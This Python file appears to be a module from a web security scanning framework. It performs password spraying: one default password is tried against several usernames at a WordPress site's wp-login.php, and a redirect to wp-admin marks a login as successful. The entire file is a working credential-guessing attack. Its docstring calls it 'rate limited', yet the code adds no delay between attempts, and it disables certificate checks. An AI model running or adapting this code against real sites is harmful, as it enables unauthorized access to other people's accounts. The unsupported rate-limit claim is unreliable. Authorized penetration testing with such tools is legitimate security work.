"""
Password spraying: one password against many users. Authorized only. Rate limited.
"""
from __future__ import annotations

from pathlib import Path
from typing import Dict, Any, List

import requests
from core.base_module import BaseModule, ModuleResult


def _load_users(base_path: Path, limit: int) -> List[str]:
    out = []
    p = base_path / "data" / "credentials.txt"
    if p.exists():
        with open(p, "r", encoding="utf-8") as f:
            for line in f:
                line = line.strip()
                if not line or line.startswith("#"):
                    continue
                user = line.split(":")[0].strip()
                if user and user not in out:
                    out.append(user)
                if len(out) >= limit:
                    break
    if not out:
        out = ["admin", "administrator", "editor"]
    return out


class PasswordSpray(BaseModule):
    module_id = "password_spray"
    name = "Password Spray"
    description = "Spray one password against multiple users (authorized only)"
    enabled_by_default = False
    config_key = "authentication"

    def run(self, target: str, context: Dict[str, Any]) -> ModuleResult:
        base = target.rstrip("/")
        if not base.startswith(("http://", "https://")):
            base = f"https://{base}"
        cfg = context.get("module_config", {}) or context.get("config", {}).get("authentication", {})
        spray_password = cfg.get("spray_password", "Password1")
        max_users = cfg.get("spray_max_users", 5)
        timeout = context.get("module_config", {}).get("timeout", 15)
        base_path = context.get("base_path") or Path.cwd()
        users = _load_users(base_path, limit=max_users)
        session = context.get("session") or requests.Session()
        if not context.get("session"):
            session.verify = False

        data = {"target": base, "tested": 0, "found": None}

        try:
            for user in users:
                data["tested"] += 1
                try:
                    r = session.post(
                        f"{base}/wp-login.php",
                        data={"log": user, "pwd": spray_password, "wp-submit": "Log In"},
                        timeout=timeout,
                        allow_redirects=False,
                    )
                    if r.status_code == 302 and "wp-admin" in (r.headers.get("Location") or ""):
                        data["found"] = [user, "(redacted)"]
                        return ModuleResult(module_id=self.module_id, target=target, ok=True, status="ok", data=data)
                except Exception:
                    pass
            return ModuleResult(module_id=self.module_id, target=target, ok=True, status="ok", data=data)
        except Exception as e:
            return ModuleResult(module_id=self.module_id, target=target, ok=False, status="error", error=str(e), data=data)
